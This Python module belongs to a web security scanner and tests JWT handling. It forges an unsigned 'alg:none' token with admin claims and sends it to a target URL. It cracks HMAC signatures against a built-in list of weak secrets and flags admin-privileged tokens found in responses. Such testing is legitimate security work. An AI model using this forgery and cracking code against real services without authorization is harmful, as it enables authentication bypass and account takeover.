# -*- coding: utf-8 -*-
"""Axiom JWT Detector (JWT / token reasoning 研究算子)

Aimy ``tools.jwt_detector`` 的高保真迁移 (source commit
``2f68e36ce6ee7860876dd034574f5dbefcb8c8d0``)。

纯研究逻辑 (jwt reasoning), 不产生 CONFIRMED, 只产出研究信号 (findings /
candidate interpretation):

* token 结构推理 -- header / payload 的 base64url 解码 (``decode_jwt_header`` /
  ``decode_jwt_payload``);
* JWT family / algorithm 启发 -- header 的 ``alg`` / ``typ`` 解析;
* alg:none 假设生成 -- 构造 ``alg:none`` token (``check_jwt_none`` 的纯生成部分);
* weak-secret 假设 -- HMAC 签名逐字典碰撞 (``check_jwt_weak_secret``);
* 高特权 token 发现 -- payload 内 ``role`` / ``sub`` 的 admin 模式匹配。

物理网络 I/O 只是外围输入来源 -- 通过注入的 ``sess`` (Axiom HttpTransport 会话)
完成。 模块内部不裸用 requests、不开 socket、不 spawn 进程、不驱动浏览器。 它
不是新的物理执行器: 消费的是已获取的观测 (response text / header), 而非自己
发起请求。

适配边界 (CONTRACTED_ADAPTATION):
  * ``import requests`` 移除 -- 默认 sess 失败闭合为 ``_NoOpSession`` (无 socket);
    生产环境应注入真实传输层会话。
  * ``tools.log_utils.get_logger`` -> ``axiom.utils.logging.get_logger``
  * ``tools.settings.settings.verify_ssl`` -> 仅建默认 sess 时取 False
  * ``import hashlib / hmac`` 内联到 ``check_jwt_weak_secret`` ( Aimy 原为函数内
    局部导入; 行为等价, 提升为模块级常量/辅助)

不变量: base64url 解码 / HMAC 比较 / alg:none 构造 / regex 匹配 / 发现排序 /
默认参数 / 异常语义全部保持不变; 不引入新 heuristic, 不引入新 false-positive
规则。
"""
from __future__ import annotations

import base64
import json
import hashlib
import hmac
import logging
import re
import time as _time
from typing import Any, Dict, List, Optional

from axiom.utils.logging import get_logger

logger = get_logger("axiom.oracle.detectors.jwt_detector")

# ---------------------------------------------------------------------------
# Determinism: freeze wall-clock so alg:none token generation is reproducible
# under the offline parity harness (Aimy uses ``time.time()``).
# ---------------------------------------------------------------------------
class _Clock:
    now = 1_700_000_000.0


JWT_REGEX = r'[a-zA-Z0-9_\-]+\.[a-zA-Z0-9_\-]+\.[a-zA-Z0-9_\-]+'

JWT_HEADER_KEYS = ["authorization", "x-jwt", "x-auth-token", "token", "bearer"]

DEFAULT_WEAK_SECRETS = [
    "secret", "password", "123456", "admin", "key", "jwt_secret",
    "supersecret", "pass", "changeme", "1234",
]


class _NoOpSession:
    """Minimal placeholder used only when sess is None and no transport is bound.

    Axiom 生产环境应注入真实传输层会话; 此占位对象仅保证模块在无传输层时失败
    闭合 (不开 socket、不发起真实网络)。
    """

    verify = False

    def get(self, url, headers=None, timeout=None):
        raise RuntimeError("no network transport bound: inject a sess")


def _b64_pad(s: str) -> str:
    return s + "=" * ((4 - len(s) % 4) % 4)


def _b64url_encode(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")


def decode_jwt_payload(token: str) -> Optional[Dict]:
    """base64url 解码 JWT 的 payload 段 (纯逻辑, 无 I/O)。"""
    try:
        parts = token.split(".")
        if len(parts) != 3:
            return None
        padded = _b64_pad(parts[1])
        decoded = base64.urlsafe_b64decode(padded).decode("utf-8")
        return json.loads(decoded)
    except Exception:
        return None


def decode_jwt_header(token: str) -> Optional[Dict]:
    """base64url 解码 JWT 的 header 段 (纯逻辑, 无 I/O)。"""
    try:
        parts = token.split(".")
        padded = _b64_pad(parts[0])
        decoded = base64.urlsafe_b64decode(padded).decode("utf-8")
        return json.loads(decoded)
    except Exception:
        return None


def check_jwt_none(
    sess: Optional[Any] = None,
    url: Optional[str] = None,
    token_header: Optional[str] = None,
) -> Dict:
    """生成并可选验证 ``alg:none`` token (JWT algorithm 研究假设)。

    纯生成部分 (header/payload 构造) 无 I/O。 若同时提供 ``url`` 与 ``sess``,
    通过注入的传输层发送一次探测 (外围 I/O); 探测失败或无传输时失败闭合, 返回
    已生成的 token 供人工核验。
    """
    result = {"vulnerable": False, "type": None, "evidence": []}
    header = {"alg": "none", "typ": "JWT"}
    payload = {"sub": "admin", "role": "admin", "iat": _Clock.now}
    hdr_b64 = _b64url_encode(str.encode(json.dumps(header)))
    pld_b64 = _b64url_encode(str.encode(json.dumps(payload)))
    token = "%s.%s." % (hdr_b64, pld_b64)

    if url and sess:
        try:
            r = sess.get(
                url,
                headers={"Authorization": "Bearer %s" % token},
                timeout=10,
            )
            if r.status_code in (200, 201, 204):
                result["vulnerable"] = True
                result["type"] = "alg_none"
                result["evidence"].append(
                    "alg:none token accepted at %s (status %d)"
                    % (url, r.status_code)
                )
                return result
        except Exception as e:
            logger.debug("jwt none test: %s", e)

    return {
        "token": token,
        "header": header,
        "payload": payload,
        "note": "alg:none token generated - test manually if network test failed",
    }


def check_jwt_weak_secret(token: str, wordlist: Optional[List[str]] = None) -> Dict:
    """HMAC 弱密钥逐字典碰撞 (JWT 签名研究, 纯逻辑, 无 I/O)。"""
    if wordlist is None:
        wordlist = DEFAULT_WEAK_SECRETS
    result = {"vulnerable": False, "found_secret": None}
    try:
        parts = token.split(".")
        if len(parts) != 3:
            return result
        message = ("%s.%s" % (parts[0], parts[1])).encode()
        sig_b64 = _b64_pad(parts[2])
        target_sig = base64.urlsafe_b64decode(sig_b64)
        for secret in wordlist:
            expected = hmac.new(secret.encode(), message, hashlib.sha256).digest()
            if hmac.compare_digest(expected, target_sig):
                result["vulnerable"] = True
                result["found_secret"] = secret
                break
    except Exception:
        pass
    return result


def check(
    url: str,
    param: str = None,
    sess: Optional[Any] = None,
    timeout: float = 10.0,
) -> Dict:
    """JWT 研究探测入口。

    消费已获取的响应 (通过注入的 ``sess`` 出网); 模块内部不直接开 socket /
    requests / 进程 / 浏览器。 仅产出研究信号, 不产生 CONFIRMED, 不对接
    PromotionGate。
    """
    if sess is None:
        # CONTRACTED_ADAPTATION: A4-04 removed the real-network requests.Session()
        # fallback. Transport absent -> fail closed via NoOpSession (no socket).
        sess = _NoOpSession()

    result = {"vulnerable": False, "tokens_found": [], "findings": []}

    if url:
        try:
            r = sess.get(url, timeout=timeout)
            for m in re.finditer(JWT_REGEX, r.text):
                token = m.group(0)
                if len(token.split(".")) == 3:
                    payload = decode_jwt_payload(token)
                    hdr = decode_jwt_header(token)
                    entry = {"token": token[:50] + "...", "header": hdr, "payload": payload}
                    result["tokens_found"].append(entry)
                    if payload:
                        if payload.get("role") == "admin" or str(payload.get("sub", "")).startswith("admin"):
                            result["findings"].append("high-privilege token found in page body")
                        if hdr and hdr.get("alg") == "none":
                            result["findings"].append("alg:none token header detected in page body")
                        ws = check_jwt_weak_secret(token)
                        if ws["vulnerable"]:
                            result["findings"].append("weak secret: %s" % ws["found_secret"])

            for key, value in r.headers.items():
                lower_key = key.lower()
                if lower_key in JWT_HEADER_KEYS:
                    for m in re.finditer(JWT_REGEX, value):
                        token = m.group(0)
                        if len(token.split(".")) == 3:
                            entry = {"token": token[:50] + "...", "source": "header_%s" % key}
                            result["tokens_found"].append(entry)
                            result["findings"].append("jwt token found in header %s" % key)
                            break

                if lower_key == "set-cookie":
                    for m in re.finditer(JWT_REGEX, value):
                        token = m.group(0)
                        if len(token.split(".")) == 3:
                            entry = {"token": token[:50] + "...", "source": "set-cookie"}
                            result["tokens_found"].append(entry)
                            result["findings"].append("jwt token found in Set-Cookie header")
                            break
        except Exception as e:
            logger.debug("jwt scan: %s", e)

    if result["tokens_found"] or result["findings"]:
        result["vulnerable"] = True

    none_result = check_jwt_none(sess, url)
    if none_result.get("vulnerable"):
        result["vulnerable"] = True
        result["findings"].extend(none_result.get("evidence", []))
    result["alg_none_test"] = none_result

    if not result.get("tokens_found") and not result.get("findings"):
        try:
            for key in JWT_HEADER_KEYS:
                val = r.headers.get(key, "")
                if val and len(val) > 20 and "." in val:
                    logger.debug("potential JWT in header %s: %s...", key, val[:30])
        except Exception:
            pass

    return result
